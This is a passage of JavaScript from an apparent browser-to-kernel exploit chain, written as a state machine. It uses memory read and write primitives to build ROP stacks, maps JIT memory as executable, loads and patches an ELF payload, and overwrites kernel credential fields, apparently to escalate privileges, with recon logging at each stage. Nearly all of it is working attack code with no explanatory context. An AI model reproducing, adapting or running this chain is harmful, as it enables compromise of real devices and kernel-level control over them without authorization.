          rq(q115ElfBase + 0x1E828); var q115PbLo = R_LO, q115PbHi = R_HI;
          rq(q115ElfBase + 0x38068); var q115PcLo = R_LO, q115PcHi = R_HI;
          sb('KRECON_DQ115_ELFPATCH', 'a=' + h32(q115PaHi) + ':' + h32(q115PaLo) + '|b=' + h32(q115PbHi) + ':' + h32(q115PbLo) + '|c=' + h32(q115PcHi) + ':' + h32(q115PcLo) + '|want=840f1423:0000fb81');
          wqh(q115ElfDst + 0x7F000, 0x7788b848, 0x33445566);
          wqh(q115ElfDst + 0x7F008, 0x89481122, 0x9090c307);
          q115StubAddr = q115ElfBase + 0x7F000;
          rq(q115StubAddr); var q115Sc0Lo = R_LO, q115Sc0Hi = R_HI;
          rq(q115StubAddr + 8); var q115Sc1Lo = R_LO, q115Sc1Hi = R_HI;
          sb('KRECON_DQ115_STUBCHK', 'q0=' + h32(q115Sc0Hi) + ':' + h32(q115Sc0Lo) + '|q1=' + h32(q115Sc1Hi) + ':' + h32(q115Sc1Lo) + '|want=33445566:7788b848,9090c307:89481122');
          rq(q115ElfBase); q115MgLo = R_LO; q115MgHi = R_HI;
          var q115I0Lo = (q115Img[0] | (q115Img[1] << 8) | (q115Img[2] << 16) | (q115Img[3] << 24)) >>> 0;
          var q115I0Hi = (q115Img[4] | (q115Img[5] << 8) | (q115Img[6] << 16) | (q115Img[7] << 24)) >>> 0;
          var q115Img0Ok = (q115MgLo === q115I0Lo && q115MgHi === q115I0Hi) ? 1 : 0;
          if (q115RlCnt > 0) {
            rq(q115ElfBase + q115RlOff1); q115RlLo = R_LO; q115RlHi = R_HI;
            q115RlWant = q115RlWant1Lo + q115RlWant1Hi * 4294967296;
            q115RlOk = (q115RlLo === q115RlWant1Lo && q115RlHi === q115RlWant1Hi) ? 1 : 0;
          } else {
            q115RlOk = 1;
          }
          sb('KRECON_DQ115_ELF', 'base=' + h32(hi32(q115ElfBase)) + ':' + h32(lo32(q115ElfBase)) + '|entry=' + h32(hi32(q115ElfEntry)) + ':' + h32(lo32(q115ElfEntry)) + '|bias=' + h32(hi32(q115Bias)) + ':' + h32(lo32(q115Bias)) + '|img0=' + h32(q115MgHi) + ':' + h32(q115MgLo) + '|want0=' + h32(q115I0Hi) + ':' + h32(q115I0Lo) + '|imgok=' + q115Img0Ok + '|relok=' + q115RlOk + '|rel=' + h32(q115RlHi) + ':' + h32(q115RlLo) + '|sel=' + h32(q115PatchByte));
          if (!q115Img0Ok) { sb('KRECON_DQ115_FAIL', 'elfchk'); st = 72; break; }
          if (!q115RlOk) { sb('KRECON_DQ115_FAIL', 'relchk'); st = 72; break; }
          st = 221;
          break;
        case 221:
          var q115Sp1 = rs(stage + 0x1D500);
          var q115Sp2 = rs(stage + 0x1D510);
          var q115Sp3 = rs(stage + 0x1D520);
          w32(stage + 0x1D400, q115GetpidLo); w32(stage + 0x1D404, q115GetpidHi);
          w32(stage + 0x1D408, q115Sp1[0]); w32(stage + 0x1D40C, q115Sp1[1]);
          w32(stage + 0x1D410, q115Sp2[0]); w32(stage + 0x1D414, q115Sp2[1]);
          w32(stage + 0x1D418, q115KpipeLo); w32(stage + 0x1D41C, q115KpipeHi);
          add64p(0x80ef0000, 0xffffffff, slideLo, slideHi);
          var q115KdLo = BLO, q115KdHi = BHI;
          w32(stage + 0x1D420, q115KdLo); w32(stage + 0x1D424, q115KdHi);
          w32(stage + 0x1D428, q115Sp3[0]); w32(stage + 0x1D42C, q115Sp3[1]);
          w32(stage + 0x1D510, q115MasterFd); w32(stage + 0x1D514, q115VictimFd);
          w32(stage + 0x1D520, 0); w32(stage + 0x1D524, 0);
          wqh(q115StackTop + 0x00, lo32(RAXG), hi32(RAXG));
          wqh(q115StackTop + 0x08, 0, 0);
          wqh(q115StackTop + 0x10, 0, 0xfffe0000);
          wqh(q115StackTop + 0x18, 0, 0);
          wqh(q115StackTop + 0x20, lo32(POP_RSI), hi32(POP_RSI));
          wqh(q115StackTop + 0x28, lo32(SCR - 0x9cf0), hi32(SCR - 0x9cf0));
          wqh(q115StackTop + 0x30, lo32(T), hi32(T));
          wqh(q115StackTop + 0x38, lo32(W4), hi32(W4));
          rq(q115StackTop); var q115Sk0Lo = R_LO, q115Sk0Hi = R_HI;
          rq(q115StackTop + 0x20); var q115Sk1Lo = R_LO, q115Sk1Hi = R_HI;
          rq(q115StackTop + 0x30); var q115Sk2Lo = R_LO, q115Sk2Hi = R_HI;
          rq(q115StackTop + 0x38); var q115Sk3Lo = R_LO, q115Sk3Hi = R_HI;
          sb('KRECON_DQ115_STKCHK', 'stk=' + h32(hi32(q115StackTop)) + ':' + h32(lo32(q115StackTop)) + '|q0=' + h32(q115Sk0Hi) + ':' + h32(q115Sk0Lo) + '|q20=' + h32(q115Sk1Hi) + ':' + h32(q115Sk1Lo) + '|q30=' + h32(q115Sk2Hi) + ':' + h32(q115Sk2Lo) + '|q38=' + h32(q115Sk3Hi) + ':' + h32(q115Sk3Lo));
          sb('KRECON_DQ115_READY', 'entry=' + h32(hi32(q115ElfEntry)) + ':' + h32(lo32(q115ElfEntry)) + '|args=' + h32(lo32(stage + 0x1D400)) + '|getpid=' + h32(q115GetpidHi) + ':' + h32(q115GetpidLo) + '|kdata=' + h32(q115KdHi) + ':' + h32(q115KdLo) + '|kpipe=' + h32(q115KpipeHi) + ':' + h32(q115KpipeLo) + '|pipe=' + q115Pipe0 + ',' + q115Pipe1 + '|pair=' + q115MasterFd + ',' + q115VictimFd + '|stk=' + h32(hi32(q115StackTop)) + ':' + h32(lo32(q115StackTop)));
          st = 240;
          break;
        case 240:
          sv13lo = lo32(q115StubAddr); sv13hi = hi32(q115StubAddr);
          sv15lo = lo32(q115StackTop); sv15hi = hi32(q115StackTop);
          sb('KRECON_DQ115_STUBTRIG', 'stub=' + h32(hi32(q115StubAddr)) + ':' + h32(lo32(q115StubAddr)) + '|stk=' + h32(hi32(q115StackTop)) + ':' + h32(lo32(q115StackTop)));
          req(0, stage + 0x1D600, 0, 0, 0, 0, 0);
          st = 241;
          break;
        case 241:
          sv13lo = lo32(RAXG); sv13hi = hi32(RAXG);
          sv15lo = lo32(SSP); sv15hi = hi32(SSP);
          rq(stage + 0x1D600);
          var q115StubOk = (R_LO === 0x55667788 && R_HI === 0x11223344) ? 1 : 0;
          sb('KRECON_DQ115_STUBRET', 'out=' + h32(R_HI) + ':' + h32(R_LO) + '|ok=' + q115StubOk);
          if (!q115StubOk) { sb('KRECON_DQ115_FAIL', 'stub'); st = 72; break; }
          st = 222;
          break;
        case 222:
          w32(bufVa, entLo[activeJ]);
          w32(bufVa + 4, entHi[activeJ]);
          setCmd(bufVa, victimVa + chunkOff(entI[activeJ]) + entOff[activeJ], 8);
          req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
          req(240, tsVa, 0, 0, 0, 0, 0);
          st = 223;
          break;
        case 223:
          req(92, hitFd, 3, 0, 0, 0, 0);
          st = 224;
          break;
        case 224:
          sb('KRECON_DQ115_FDREST', 'fcntl=' + pstr(0));
          w32(stage + 0x1D520, 0); w32(stage + 0x1D524, 0);
          sv13lo = lo32(q115ElfEntry); sv13hi = hi32(q115ElfEntry);
          sv15lo = lo32(q115StackTop); sv15hi = hi32(q115StackTop);
          sb('KRECON_DQ115_TRIGGER', 'entry=' + h32(hi32(q115ElfEntry)) + ':' + h32(lo32(q115ElfEntry)) + '|arg=' + h32(lo32(stage + 0x1D400)));
          req(0, stage + 0x1D400, 0, 0, 0, 0, 0);
          st = 225;
          break;
        case 225:
          sv13lo = lo32(RAXG); sv13hi = hi32(RAXG);
          sv15lo = lo32(SSP); sv15hi = hi32(SSP);
          rq(stage + 0x1D520);
          var q115Out = R_LO | 0;
          sb('KRECON_DQ115_ELDR', 'out=' + q115Out + '|raw=' + h32(R_HI) + ':' + h32(R_LO) + '|ret=1');
          st = 31;
          break;
        case 250:
          wq(stage + 0x8100, 0);
          wq(stage + 0x8108, 0);
          q115ChainAt(stage + 0x8008);
          sv13lo = lo32(jxRx); sv13hi = hi32(jxRx);
          sv15lo = lo32(stage + 0x8008); sv15hi = hi32(stage + 0x8008);
          sb('KRECON_DQ115_SANITY', 'entry=' + h32(hi32(jxRx)) + ':' + h32(lo32(jxRx)) + '|stk=' + h32(lo32(stage + 0x8008)));
          req(0, stage + 0x8100, 0, 0, 0, 0, 0);
          st = 251;
          break;
        case 251:
          sv13lo = lo32(RAXG); sv13hi = hi32(RAXG);
          sv15lo = lo32(SSP); sv15hi = hi32(SSP);
          rq(stage + 0x8100);
          var q115SanOk = (R_LO === 0x55667788 && R_HI === 0x11223344) ? 1 : 0;
          sb('KRECON_DQ115_SANRET', 'out=' + h32(R_HI) + ':' + h32(R_LO) + '|ok=' + q115SanOk);
          if (!q115SanOk) { sb('KRECON_DQ115_FAIL', 'sanity'); st = 72; break; }
          q115StubW(jxRw + 0x100);
          rq(jxRx + 0x100);
          var q115Sm1Lo = R_LO, q115Sm1Hi = R_HI;
          sb('KRECON_DQ115_SMCHK', 'q=' + h32(q115Sm1Hi) + ':' + h32(q115Sm1Lo));
          st = 252;
          break;
        case 252:
          wq(stage + 0x8100, 0); wq(stage + 0x8108, 0);
          q115ChainAt(stage + 0x8008);
          sv13lo = lo32(jxRx + 0x100); sv13hi = hi32(jxRx + 0x100);
          sv15lo = lo32(stage + 0x8008); sv15hi = hi32(stage + 0x8008);
          sb('KRECON_DQ115_STUB_SM1', 'stub=' + h32(hi32(jxRx + 0x100)) + ':' + h32(lo32(jxRx + 0x100)) + '|stk=' + h32(lo32(stage + 0x8008)));
          req(0, stage + 0x8100, 0, 0, 0, 0, 0);
          st = 253;
          break;
        case 253:
          sv13lo = lo32(RAXG); sv13hi = hi32(RAXG);
          sv15lo = lo32(SSP); sv15hi = hi32(SSP);
          rq(stage + 0x8100);
          var q115Ok252 = (R_LO === 0x55667788 && R_HI === 0x11223344) ? 1 : 0;
          sb('KRECON_DQ115_STUB_SM1RET', 'out=' + h32(R_HI) + ':' + h32(R_LO) + '|ok=' + q115Ok252);
          if (!q115Ok252) { sb('KRECON_DQ115_FAIL', 'STUB_SM1RET'); st = 72; break; }
          st = 270;
          break;
        case 254:
          req(533, 0, 0x4000, 7, 0, 0, 0);
          st = 255;
          break;
        case 255:
          q115FSJx = numAt(0);
          sb('KRECON_DQ115_FSJX', 'fd=' + pstr(0));
          if (q115FSJx <= 0 || q115FSJx > 0x100000) { sb('KRECON_DQ115_FAIL', 'fsjx'); st = 72; break; }
          req(534, q115FSJx, 3, 0, 0, 0, 0);
          st = 256;
          break;
        case 256:
          q115FSAlias = numAt(0);
          sb('KRECON_DQ115_FSALIAS', 'fd=' + pstr(0));
          if (q115FSAlias <= 0 || q115FSAlias > 0x100000) { sb('KRECON_DQ115_FAIL', 'fsalias'); st = 72; break; }
          req(477, 0, 0x4000, 5, 1, q115FSJx, 0);
          st = 257;
          break;
        case 257:
          q115FSRx = numAt(0);
          sb('KRECON_DQ115_FSRX', 'rx=' + h32(hi32(q115FSRx)) + ':' + h32(lo32(q115FSRx)));
          if (!(q115FSRx > 0x10000 && q115FSRx < 0x800000000000)) { sb('KRECON_DQ115_FAIL', 'fsrx'); st = 72; break; }
          req(477, 0, 0x4000, 3, 1, q115FSAlias, 0);
          st = 258;
          break;
        case 258:
          q115FSRw = numAt(0);
          sb('KRECON_DQ115_FSRW', 'rw=' + h32(hi32(q115FSRw)) + ':' + h32(lo32(q115FSRw)));
          if (!(q115FSRw > 0x10000 && q115FSRw < 0x800000000000)) { sb('KRECON_DQ115_FAIL', 'fsrw'); st = 72; break; }
          q115StubW(q115FSRw + 0x100);
          rq(q115FSRx + 0x100);
          var q115Sm2Lo = R_LO, q115Sm2Hi = R_HI;
          sb('KRECON_DQ115_SM2CHK', 'q=' + h32(q115Sm2Hi) + ':' + h32(q115Sm2Lo));
          st = 259;
          break;
        case 259:
          wq(stage + 0x8100, 0); wq(stage + 0x8108, 0);
          q115ChainAt(stage + 0x8008);
          sv13lo = lo32(q115FSRx + 0x100); sv13hi = hi32(q115FSRx + 0x100);
          sv15lo = lo32(stage + 0x8008); sv15hi = hi32(stage + 0x8008);
          sb('KRECON_DQ115_STUB_SM2', 'stub=' + h32(hi32(q115FSRx + 0x100)) + ':' + h32(lo32(q115FSRx + 0x100)) + '|stk=' + h32(lo32(stage + 0x8008)));
          req(0, stage + 0x8100, 0, 0, 0, 0, 0);
          st = 260;
          break;
        case 260:
          sv13lo = lo32(RAXG); sv13hi = hi32(RAXG);
          sv15lo = lo32(SSP); sv15hi = hi32(SSP);
          rq(stage + 0x8100);
          var q115Ok259 = (R_LO === 0x55667788 && R_HI === 0x11223344) ? 1 : 0;
          sb('KRECON_DQ115_STUB_SM2RET', 'out=' + h32(R_HI) + ':' + h32(R_LO) + '|ok=' + q115Ok259);
          if (!q115Ok259) { sb('KRECON_DQ115_FAIL', 'STUB_SM2RET'); st = 72; break; }
          req(533, 0, 0x80000, 7, 0, 0, 0);
          st = 261;
          break;
        case 261:
          q115BigJx = numAt(0);
          sb('KRECON_DQ115_BIGJX', 'fd=' + pstr(0));
          if (q115BigJx <= 0 || q115BigJx > 0x100000) { sb('KRECON_DQ115_FAIL', 'bigjx'); st = 72; break; }
          req(534, q115BigJx, 3, 0, 0, 0, 0);
          st = 262;
          break;
        case 262:
          q115BigAlias = numAt(0);
          sb('KRECON_DQ115_BIGALIAS', 'fd=' + pstr(0));
          if (q115BigAlias <= 0 || q115BigAlias > 0x100000) { sb('KRECON_DQ115_FAIL', 'bigalias'); st = 72; break; }
          req(477, 0, 0x80000, 5, 1, q115BigJx, 0);
          st = 263;
          break;
        case 263:
          var q115Map1 = numAt(0);
          sb('KRECON_DQ115_MAP1', 'rx=' + h32(hi32(q115Map1)) + ':' + h32(lo32(q115Map1)));
          if (!(q115Map1 > 0x10000 && q115Map1 < 0x800000000000)) { sb('KRECON_DQ115_FAIL', 'rxmap'); st = 72; break; }
          q115ElfBase = q115Map1;
          req(477, 0, 0x80000, 3, 1, q115BigAlias, 0);
          st = 264;
          break;
        case 264:
          var q115Map2 = numAt(0);
          sb('KRECON_DQ115_MAP2', 'rw=' + h32(hi32(q115Map2)) + ':' + h32(lo32(q115Map2)));
          if (!(q115Map2 > 0x10000 && q115Map2 < 0x800000000000)) { sb('KRECON_DQ115_FAIL', 'rwmap'); st = 72; break; }
          q115ElfDst = q115Map2;
          q115StubW(q115ElfDst + 0x100);
          rq(q115ElfBase + 0x100);
          var q115BgLo = R_LO, q115BgHi = R_HI;
          sb('KRECON_DQ115_BGCHK', 'q=' + h32(q115BgHi) + ':' + h32(q115BgLo));
          st = 265;
          break;
        case 265:
          wq(stage + 0x8100, 0); wq(stage + 0x8108, 0);
          q115ChainAt(stage + 0x8008);
          sv13lo = lo32(q115ElfBase + 0x100); sv13hi = hi32(q115ElfBase + 0x100);
          sv15lo = lo32(stage + 0x8008); sv15hi = hi32(stage + 0x8008);
          sb('KRECON_DQ115_STUB_BIG', 'stub=' + h32(hi32(q115ElfBase + 0x100)) + ':' + h32(lo32(q115ElfBase + 0x100)) + '|stk=' + h32(lo32(stage + 0x8008)));
          req(0, stage + 0x8100, 0, 0, 0, 0, 0);
          st = 266;
          break;
        case 266:
          sv13lo = lo32(RAXG); sv13hi = hi32(RAXG);
          sv15lo = lo32(SSP); sv15hi = hi32(SSP);
          rq(stage + 0x8100);
          var q115Ok265 = (R_LO === 0x55667788 && R_HI === 0x11223344) ? 1 : 0;
          sb('KRECON_DQ115_STUB_BIGRET', 'out=' + h32(R_HI) + ':' + h32(R_LO) + '|ok=' + q115Ok265);
          if (!q115Ok265) { sb('KRECON_DQ115_FAIL', 'STUB_BIGRET'); st = 72; break; }
          req(477, 0, 0x80000, 7, 1, q115BigJx, 0);
          st = 267;
          break;
        case 267:
          q115Rwx = numAt(0);
          sb('KRECON_DQ115_MAP3', 'rwx=' + h32(hi32(q115Rwx)) + ':' + h32(lo32(q115Rwx)));
          if (!(q115Rwx > 0x10000 && q115Rwx < 0x800000000000)) { sb('KRECON_DQ115_FAIL', 'rwxmap'); st = 72; break; }
          st = 268;
          break;
        case 268:
          wq(stage + 0x8100, 0); wq(stage + 0x8108, 0);
          q115ChainAt(stage + 0x8008);
          sv13lo = lo32(q115Rwx + 0x100); sv13hi = hi32(q115Rwx + 0x100);
          sv15lo = lo32(stage + 0x8008); sv15hi = hi32(stage + 0x8008);
          sb('KRECON_DQ115_STUB_RWX', 'stub=' + h32(hi32(q115Rwx + 0x100)) + ':' + h32(lo32(q115Rwx + 0x100)) + '|stk=' + h32(lo32(stage + 0x8008)));
          req(0, stage + 0x8100, 0, 0, 0, 0, 0);
          st = 269;
          break;
        case 269:
          sv13lo = lo32(RAXG); sv13hi = hi32(RAXG);
          sv15lo = lo32(SSP); sv15hi = hi32(SSP);
          rq(stage + 0x8100);
          var q115Ok268 = (R_LO === 0x55667788 && R_HI === 0x11223344) ? 1 : 0;
          sb('KRECON_DQ115_STUB_RWXRET', 'out=' + h32(R_HI) + ':' + h32(R_LO) + '|ok=' + q115Ok268);
          if (!q115Ok268) { sb('KRECON_DQ115_FAIL', 'STUB_RWXRET'); st = 72; break; }
          q115ElfBase = q115Rwx;
          q115ElfDst = q115Rwx;
          sb('KRECON_DQ115_ELFBASE', 'base=' + h32(hi32(q115ElfBase)) + ':' + h32(lo32(q115ElfBase)) + '|dst=' + h32(hi32(q115ElfDst)) + ':' + h32(lo32(q115ElfDst)) + '|mode=rwx7m');
          st = 275;
          break;
        case 270:
          w32(stage + 0x3180, q115CredLo); w32(stage + 0x3184, q115CredHi);
          add64(fcredLo, fcredHi, 0x68);
          qFakeWrite(ALO, AHI, 8, 0x3180);
          st = 271;
          break;
        case 271:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'credrest1'); st = 72; break; }
          add64(fcredLo, fcredHi, 0x68);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 272;
          break;
        case 272:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'credrest2'); st = 72; break; }
          rq(stage + 0x2000);
          var q115RestLo = R_LO, q115RestHi = R_HI;
          var q115RestOk = (q115RestLo === q115CredLo && q115RestHi === q115CredHi) ? 1 : 0;
          sb('KRECON_DQ115_CREDREST', 'val=' + h32(q115RestHi) + ':' + h32(q115RestLo) + '|ok=' + q115RestOk);
          if (!q115RestOk) { sb('KRECON_DQ115_FAIL', 'credrest'); st = 72; break; }
          w32(bufVa, entLo[activeJ]); w32(bufVa + 4, entHi[activeJ]);
          setCmd(bufVa, victimVa + chunkOff(entI[activeJ]) + entOff[activeJ], 8);
          req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
          req(240, tsVa, 0, 0, 0, 0, 0);
          st = 273;
          break;
        case 273:
          req(92, hitFd, 3, 0, 0, 0, 0);
          st = 274;
          break;
        case 274:
          var q115FdFl2 = resB[0] >>> 0;
          var q115FdOk2 = (q115FdFl2 !== 3 && q115FdFl2 < 0x10000) ? 1 : 0;
          sb('KRECON_DQ115_FDREST2', 'fcntl=' + pstr(0) + '|hitFd=' + hitFd + '|ok=' + q115FdOk2);
          if (!q115FdOk2) { sb('KRECON_DQ115_FAIL', 'fdrestore2'); st = 72; break; }
          st = 254;
          break;
        case 275:
          var q115ClrHi = (q115CredHi & 0xDFFFFFFF) >>> 0;
          w32(stage + 0x3180, q115CredLo); w32(stage + 0x3184, q115ClrHi);
          add64(fcredLo, fcredHi, 0x68);
          qFakeWrite(ALO, AHI, 8, 0x3180);
          st = 276;
          break;
        case 276:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'credclr1'); st = 72; break; }
          add64(fcredLo, fcredHi, 0x68);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 277;
          break;
        case 277:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'credclr2'); st = 72; break; }
          rq(stage + 0x2000);
          var q115ClrLo = R_LO, q115ClrHi2 = R_HI;
          var q115ClrWantHi = (q115CredHi & 0xDFFFFFFF) >>> 0;
          var q115ClrOk = (q115ClrLo === q115CredLo && q115ClrHi2 === q115ClrWantHi) ? 1 : 0;
          sb('KRECON_DQ115_CREDCLR', 'val=' + h32(q115ClrHi2) + ':' + h32(q115ClrLo) + '|ok=' + q115ClrOk);
          if (!q115ClrOk) { sb('KRECON_DQ115_FAIL', 'credclr'); st = 72; break; }
          w32(bufVa, entLo[activeJ]); w32(bufVa + 4, entHi[activeJ]);
          setCmd(bufVa, victimVa + chunkOff(entI[activeJ]) + entOff[activeJ], 8);
          req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
          req(240, tsVa, 0, 0, 0, 0, 0);
          st = 278;
          break;
        case 278:
          req(92, hitFd, 3, 0, 0, 0, 0);
          st = 279;
          break;
        case 279:
          var q115FdFl3 = resB[0] >>> 0;
          var q115FdOk3 = (q115FdFl3 !== 3 && q115FdFl3 < 0x10000) ? 1 : 0;
          sb('KRECON_DQ115_FDREST3', 'fcntl=' + pstr(0) + '|hitFd=' + hitFd + '|ok=' + q115FdOk3);
          if (!q115FdOk3) { sb('KRECON_DQ115_FAIL', 'fdrestore3'); st = 72; break; }
          st = 219;
          break;
        case 72:
          w32(bufVa, entLo[activeJ]);
          w32(bufVa + 4, entHi[activeJ]);
          setCmd(bufVa, victimVa + chunkOff(entI[activeJ]) + entOff[activeJ], 8);
          req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
          req(240, tsVa, 0, 0, 0, 0, 0);
          st = 73;
          break;
        case 73:
          req(92, hitFd, 3, 0, 0, 0, 0);
          st = 74;
          break;
        case 74:
          sb('KRECON_DQ115_RESTORED', 'fcntl=' + pstr(0));
          st = 31;
          break;
        case 96:
          if (rj < K) {
            w32(bufVa, entLo[rj]);
            w32(bufVa + 4, entHi[rj]);
            setCmd(bufVa, victimVa + chunkOff(entI[rj]) + entOff[rj], 8);
            req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
            req(240, tsVa, 0, 0, 0, 0, 0);
            rj++;
          } else {
            sb('KRECON_DQ115_RESTORED', 'failrestore=1|K=' + K);
            st = 31;
          }
          break;
        case 49:
          st = 31;
          break;
        case 31:
          done = 1;
          break;
      }
      if (done) break;
      if (nReq > 0) runReqs();
    }
    sb('KRECON_DQ115_SURV', 'alive=1|T=' + fHex64(T) + '|st=' + st + '|guard=' + guard);
    var ctl = -1;
    try { ctl = Math.cos(0); } catch (eT) {}
    sb('KRECON_DQ115_CTL', 'ctl=' + ctl + '|scope=' + pairStr(rp64(scopeAddr)) + '|exe=' + pairStr(rp64(exeAddr)));
  } catch (e109) {
    sb(
      'KRECON_DQ115_ERR',
      'name=' + encodeURIComponent(String((e109 && e109.name) || '')) +
        '|msg=' + encodeURIComponent(String((e109 && e109.message) || e109).slice(0, 180)),
    );
  }
})();
try { if (typeof window.__autoChainDone === 'function') window.__autoChainDone(); } catch (e) {}
